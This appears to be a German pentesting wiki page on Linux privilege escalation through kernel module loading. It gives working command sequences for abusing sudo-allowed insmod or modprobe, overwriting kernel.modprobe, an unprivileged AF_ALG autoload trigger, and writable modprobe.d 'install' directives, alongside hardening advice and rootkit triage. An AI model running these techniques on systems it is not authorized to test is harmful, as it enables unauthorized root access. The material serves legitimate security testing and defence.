# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Kernelmodule und Missbrauch von modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Fehlkonfigurationen von Kernelmodulen und des Ladens von Modulen

Die Unterstützung für Kernelmodule ist bei der Überprüfung einer Linux-Rechteausweitung ein Bereich mit hohem Schadenspotenzial. Behandle nicht jede Meldung über ein unsigniertes Modul für sich genommen als ausnutzbar, sondern nutze sie, um praktische Fragen zu klären.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Kann der aktuelle Benutzer Module über `sudo`, Capabilities oder einen beschreibbaren Hilfsprogrammpfad laden?
- Ist das Laden von Modulen weiterhin aktiviert?
- Ist die Erzwingung von Modulsignaturen deaktiviert?
- Sind Modulverzeichnisse, Moduldateien oder Konfigurationspfade von `modprobe.d` beschreibbar?<sup>[[16]](#references)</sup>
- Können Kernelprotokolle gelesen werden, um zu bestätigen, was geschehen ist?

Eine erste schnelle Prüfung beginnt mit den folgenden Kontrollen des Modulstatus, der Signaturen, der Protokollierung und des Modulbaums.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` bedeutet, dass Module weder geladen noch entladen werden können; der Wert lässt sich bis zum Neustart nicht auf `0` zurücksetzen.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` in der Kernel-Befehlszeile oder `CONFIG_MODULE_SIG_FORCE=y` erfordert gültig signierte Module; andernfalls können unsignierte Module geladen werden und den Kernel als kompromittiert kennzeichnen.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` schränkt den Zugriff auf `dmesg` nicht ein; bei `1` ist für den Zugriff `CAP_SYSLOG` erforderlich.<sup>[[1]](#references)</sup>
- Beschreibbare Pfade unter `/lib/modules/$(uname -r)/` sind gefährlich, da `modprobe` beim Laden von Modulen diesen Baum und seine Abhängigkeitsdaten durchsucht.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Ein Modul laden und Kernel-Ausgaben lesen

Wenn du berechtigt bist, ein lokales Modul zu laden, fügt `insmod` genau die von dir angegebene Datei `.ko` ein. Die Init-Funktion des Moduls wird beim Laden ausgeführt, und mit `printk()` geschriebene Meldungen landen im Kernel-Protokollpuffer, der üblicherweise mit `dmesg` ausgelesen wird.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Ein minimaler Prüfablauf verwendet `modinfo` zum Überprüfen der Metadaten, `insmod` und `rmmod` zum Laden und Entfernen eines Moduls, `lsmod` zur Bestätigung des Ladezustands und `dmesg` zum Überprüfen der Kernelprotokolle.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Wenn `sudo -l` die Ausführung von `insmod`, `modprobe` oder einem Wrapper darum erlaubt, ist das als kritisch einzustufen: `sudo -l` listet die Berechtigungen des aufrufenden Benutzers auf, und zum Laden eines Kernelmoduls ist `CAP_SYS_MODULE` erforderlich. Direkte pfadbasierte Ansätze findest du unter [Linux-Capabilities](../interesting-files-permissions/linux-capabilities.md#cap_sys_module).<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>Über sudo erlaubtes `insmod`

Eine Sudo-Regel, die einem Benutzer die Ausführung von `insmod` erlaubt, ist nicht mit der Erlaubnis vergleichbar, ein gewöhnliches Administrationshilfsprogramm auszuführen. Der Initialisierungscode des Moduls wird beim Einfügen ausgeführt; daher lautet die entscheidende Prüffrage, ob dieser Benutzer das zu ladende Modul auswählen oder ändern kann.<sup>[[3]](#references)</sup>

Der folgende allgemeine Prüfablauf wiederholt für ein potenzielles Modul die Überprüfungen, das Laden, die Statuskontrolle, die Protokollprüfung und das Entfernen.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Wenn der Benutzer eine beliebige `.ko`-Datei bereitstellen kann, sollte die Regel bei einer autorisierten Sicherheitsüberprüfung als vollständige Kompromittierung des Systems eingestuft werden. Sicherer ist es, das Laden von Modulen nicht über sudo zu delegieren. Ist dies unvermeidbar, sollten der genaue Pfad, Eigentümer, Berechtigungen, Signaturrichtlinien und der Ablauf zum Entfernen strikt beschränkt werden.<sup>[[3]](#references)[[10]](#references)</sup>

Für ein harmloses Muster zum Erstellen eines Moduls in einer kontrollierten Laborumgebung werden unten eine minimale Quelldatei und eine Makefile gezeigt; die Form `make -C /lib/modules/$(uname -r)/build M=$PWD` folgt dem dokumentierten kbuild-Workflow des Kernels für externe Module.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Erstellen und laden Sie das Modul nur in einer autorisierten Laborumgebung; kbuild erstellt das externe Modul, und die Befehle zum Laden und Entfernen rufen die Schnittstellen für Kernelmodule auf.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Prüfungen auf Missbrauch von `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` bezeichnet den Userspace-Hilfsprozess, den der Kernel bei Anforderungen zum automatischen Laden von Modulen ausführt; dieser sysctl-Wert wirkt sich auf das automatische Laden aus, nicht auf das explizite Einfügen von Modulen. Kann ein Angreifer den Wert auf einen beschreibbaren ausführbaren Pfad ändern und eine Modulanforderung auslösen, wird dieser Hilfsprozess zu einem privilegierten Pfad zur Codeausführung. Wird der Wert auf eine leere Zeichenfolge gesetzt, werden Anforderungen zum automatischen Laden deaktiviert; bei `CONFIG_STATIC_USERMODEHELPER=y` wird ein nicht leerer Wert durch den einkompilierten Pfad des statischen Hilfsprozesses überschrieben.<sup>[[1]](#references)</sup>

Prüfen Sie den aktuellen Pfad des Hilfsprozesses über die sysctl-Schnittstelle des Kernels und untersuchen Sie Eigentümer und Berechtigungen des Ziels.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Prüfen Sie, ob der sysctl-Wert, delegierte sudo-Regeln oder Dateifähigkeiten beeinflusst werden können.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Das folgende Muster ist ausschließlich für den Einsatz im Labor bestimmt: Es ändert den Pfad des Hilfsprozesses und löst eine dokumentierte Anforderung zum automatischen Laden eines Moduls aus. Verwenden Sie es nur auf einem isolierten, autorisierten System.<sup>[[1]](#references)</sup>

Verwenden Sie auf aktuellen Linux-Kernels keine unbekannte ausführbare Datei als allgemeinen Auslöser: Das automatische Laden von Modulen für benutzerdefinierte Binärformate aus älteren Versionen wurde in Linux 6.14 entfernt, während die Kernel-Dokumentation ein unbekanntes Dateisystem als Pfad für eine Anforderung zum automatischen Laden eines Moduls aufführt.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Auf gehärteten Systemen sollte dies fehlschlagen, wenn Berechtigungen nicht privilegierte Schreibzugriffe auf `kernel.modprobe` verhindern, der Pfad des Hilfsprozesses nicht beschreibbar ist oder das automatische Laden von Modulen deaktiviert ist.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Nicht privilegierter AF_ALG-Auslöser für automatisches Laden

Der oben gezeigte Dateisystemauslöser verwendet den privilegierten Befehl `mount`.<sup>[[1]](#references)</sup> Wenn AF_ALG-Sockets verfügbar sind, kann ein nicht privilegierter Aufrufer stattdessen einen Socket an einen absichtlich nicht vorhandenen Typ binden.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` fordert dann über `algif-<type>` `request_module()` an, was den konfigurierten Modul-Hilfsprozess aufruft.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Dies funktioniert auch nach der Entfernung des automatischen Ladens für unbekannte Binärformate in Linux 6.14 weiterhin. Autoloading.<sup>[[11]](#references)[[17]](#references)</sup> Ein fehlgeschlagener `bind()`-Aufruf ist zu erwarten, da der Typ nicht existiert; prüfen Sie die Nebenwirkung des Hilfsprogramms statt des Rückgabewerts des Sockets.<sup>[[17]](#references)[[18]](#references)</sup>

Richten Sie in einer autorisierten Laborumgebung zunächst den kontrollierten Hilfsprozess oder eine Regel in `modprobe.d` ein und lösen Sie dann eine Anforderung ohne `sudo` oder `CAP_SYS_MODULE` aus.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ akzeptiert für AF_ALG ein Bind-Tupel `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Dieser Pfad erfordert einen funktionsfähigen AF_ALG-Socket und einen nicht leeren Wert für `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> Auf Kernels mit `/proc/sys/crypto/af_alg_restrict` deaktiviert der Wert `2` die Erstellung von AF_ALG-Sockets; der Wert `1` schränkt Algorithmen ein, verhindert aber nicht die Anforderung eines nicht vorhandenen Typs in `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> Ein LSM kann die Modulanforderung ablehnen, bevor der Hilfsprozess aufgerufen wird.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Beschreibbare `modprobe.d`-Konfiguration und `sudo modprobe -C`

Vor der Auflösung eines Moduls liest `modprobe` `.conf`-Dateien aus Konfigurationsverzeichnissen wie `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` und `/lib/modprobe.d`, in dieser Rangfolge. Eine gleichnamige Datei in einem Verzeichnis mit höherer Priorität hat Vorrang vor der Datei in einem Verzeichnis mit niedrigerer Priorität. Noch wichtiger: Eine `install <module> <command>`-Direktive führt einen beliebigen Shell-Befehl aus, **anstatt** das Modul einzufügen. Ein beschreibbarer Konfigurationspfad kann daher dazu führen, dass ein späterer privilegierter Aufrufer von `modprobe` verzögert einen Befehl mit seinen Berechtigungen ausführt; die Durchsetzung von Kernelmodul-Signaturen authentifiziert diesen Userspace-Befehl nicht.<sup>[[16]](#references)</sup>

Prüfen Sie Verzeichnis- und Dateiberechtigungen und untersuchen Sie anschließend die effektive Konfiguration. `modprobe -n -v` eignet sich sicher zur Prüfung der Auflösung, da der Trockenlauf weder das Modul lädt noch einen `install`/`remove`-Befehl ausführt. Verwenden Sie vorzugsweise `modprobe -c` statt der veralteten Schreibweise `--showconfig`, deren Entfernung nach kmod 36 in der aktuellen kmod-Dokumentation angekündigt wird.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Eine uneingeschränkte sudo-Regel für `modprobe` ist ausnutzbar, selbst wenn beliebige `.ko`-Dateien die Signaturprüfung nicht bestehen: Mit `-C` wird ein vom Angreifer kontrolliertes Konfigurationsverzeichnis ausgewählt, aus dem der mit sudo gestartete Prozess einen `install`-Befehl ausführen kann.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Ist ein für den Kernel-Hilfsprozess sichtbares `modprobe.d`-Verzeichnis beschreibbar, kann derselbe [AF_ALG-Autoload-Auslöser](#unprivileged-af_alg-autoload-trigger) sofort eine `install algif-htprobe`-Anweisung ausführen, ohne darauf zu warten, dass ein Administrator `modprobe` aufruft.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Legen Sie in einem autorisierten Labor einen harmlosen Markierungsbefehl in einer beschreibbaren `.conf`-Datei ab, prüfen Sie die Auflösung mit `modprobe -n -v algif-htprobe` und lösen Sie anschließend den obigen Auslöser aus.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` und die Durchsetzung von Modulsignaturen verhindern das Laden von Modulen, nicht jedoch diesen Userspace-`install`-Befehl; ein leeres `kernel.modprobe` oder ein blockierter AF_ALG-Pfad verhindert diese Autoload-Möglichkeit hingegen.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Zur Abwehr sollten Sie `modprobe` nicht ohne Argumentbeschränkungen über sudo freigeben, alle Konfigurationsverzeichnisse im Besitz von root halten und vor Schreibzugriff schützen sowie unerwartete `install`/`remove`-Anweisungen überprüfen. Wenn ein vertrauenswürdiger Administrationsablauf solche Anweisungen für ein bestimmtes Modul umgehen muss, ignoriert `modprobe --ignore-install` sie für dieses benannte Modul; Abhängigkeiten können jedoch eigene Befehle enthalten.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Prüfung beschreibbarer `/lib/modules`-Verzeichnisse

Beschreibbare Modulverzeichnisse können den Austausch von Modulen, das Einschleusen schädlicher Module oder den Missbrauch des automatischen Ladens ermöglichen – je nachdem, wie `modprobe` später aufgerufen wird. `modprobe` durchsucht `/lib/modules/$(uname -r)` und verwendet beim Auflösen von Modulen die dortigen Abhängigkeitsdaten.<sup>[[8]](#references)</sup>

Prüfen Sie beschreibbare Moduldateien sowie Abhängigkeits- und Alias-Metadaten im Modulbaum der aktiven Kernelversion.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Wenn Sie beschreibbare Modulinhalte finden, untersuchen Sie, wie `modprobe` Abhängigkeiten auflöst und welche Modulmetadaten `modinfo` meldet.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Hinweise zur Abwehr:

- Sorgen Sie dafür, dass `/lib/modules` `root:root` gehört und für Benutzer nicht beschreibbar ist.<sup>[[8]](#references)</sup>
- Setzen Sie nach dem Systemstart nach Möglichkeit `kernel.modules_disabled=1`.<sup>[[1]](#references)</sup>
- Setzen Sie die Modulsignierung auf Systemen durch, die ladbare Module benötigen.<sup>[[2]](#references)</sup>
- Überwachen Sie Schreibzugriffe auf `/proc/sys/kernel/modprobe`, `/lib/modules` und die Konfigurationsverzeichnisse von `modprobe.d` sowie unerwartete Ausführungen von `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Triage bei Rootkits auf Modulebene

Ein schädliches Modul kann Systemaufrufe, VFS- oder `/proc`-Ansichten, Netzwerkpfade oder Anmeldeinformationsprüfungen manipulieren, um Prozesse und Dateien zu verbergen, Datenverkehr umzuleiten oder Geheimnisse abzufangen. Es kann sich auch aus der von `lsmod` angezeigten Modulliste entfernen. Die Persistenz kann durch Aliase oder Installationsregeln in `modprobe.d`, `/etc/modules-load.d`, eine systemd-Unit, Initramfs-Inhalte oder den Austausch einer legitimen `.ko`-Datei erreicht werden. Ein unauffälliges Ergebnis von `lsmod` ist ein nützlicher Hinweis, doch bei einer Kompromittierung auf Kernel-Ebene können vom Kernel bereitgestellte Listen unzuverlässig sein. Gleichen Sie geladene Module, Dateien auf dem Datenträger, Boot-Konfiguration, Protokolle zum Laden von Modulen und vertrauenswürdige externe Telemetriedaten miteinander ab.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Überprüfen Sie unerwartete Modulnamen, Pfade, Abhängigkeiten, Signaturen und Ladezeiten. Meldungen über Kernel-Taint und unsignierte Module sind Hinweise, aber kein Beweis für ein Rootkit. Besteht der Verdacht auf ein Rootkit, sollten Sie Beweise aus einem vertrauenswürdigen Image oder einer Wiederherstellungsumgebung sammeln, bevor Sie sich auf die Ausgabe des laufenden Kernels verlassen. Die Seite zur [Bewertung von Kernel-Sicherheitslücken](kernel-vulnerability-assessment.md) behandelt Konfiguration und diagnostische Angriffsflächen, einschließlich tracefs und angehefteter BPF-Objekte.



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Dokumentation zu /proc/sys/kernel/ — Linux-Kernel-Dokumentation](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Signierung von Kernelmodulen — Linux-Kernel-Dokumentation](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Grundlagen zu Treibern — Linux-Kernel-Dokumentation](https://docs.kernel.org/driver-api/basics.html)
- [6] [Protokollierung von Meldungen mit printk — Linux-Kernel-Dokumentation](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Externe Module erstellen — Linux-Kernel-Dokumentation](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Tag „execve-v6.14-rc1“ zusammenführen — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Linux-Handbuchseite](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Die modprobe_path-Technik wiederbeleben: Die search_binary_handler()-Korrektur umgehen — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [AF_ALG-Bindung und Modulanforderung — Linux-Kernel-Quellcode](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Aufruf des Modulhelfers — Linux-Kernel-Quellcode](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Python-Dokumentation](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Linux-Kernel-Dokumentation](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
